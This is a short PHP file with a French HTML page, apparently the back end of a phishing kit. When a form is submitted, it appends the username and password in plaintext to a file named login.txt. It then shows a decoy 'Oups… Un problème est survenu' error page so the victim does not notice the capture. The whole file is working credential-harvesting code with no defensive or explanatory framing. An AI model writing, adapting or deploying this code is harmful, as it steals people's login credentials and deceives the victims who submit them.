<?php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Récupérer les données du formulaire
    $username = $_POST['username'];
    $password = $_POST['password'];

    // Format de la ligne à écrire
    $data = "Utilisateur: " . $username . " | Mot de passe: " . $password . "\n";

    // Écrire dans login.txt (créé automatiquement si absent)
    file_put_contents("login.txt", $data, FILE_APPEND);
}
?>
<!DOCTYPE html>
<html lang="fr">
<head>
  <meta charset="UTF-8">
  <title>Erreur</title>
  <style>
    body {
      font-family: "Segoe UI", Arial, sans-serif;
      background: #f0f0f0;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
    }
    .box {
      background: #fff;
      padding: 30px;
      border-radius: 8px;
      box-shadow: 0 4px 12px rgba(0,0,0,0.25);
      text-align: center;
    }
  </style>
</head>
<body>
  <div class="box">
    <h2>Oups…</h2>
    <p>Un problème est survenu. Veuillez réessayer plus tard.</p>
  </div>
</body>
</html>
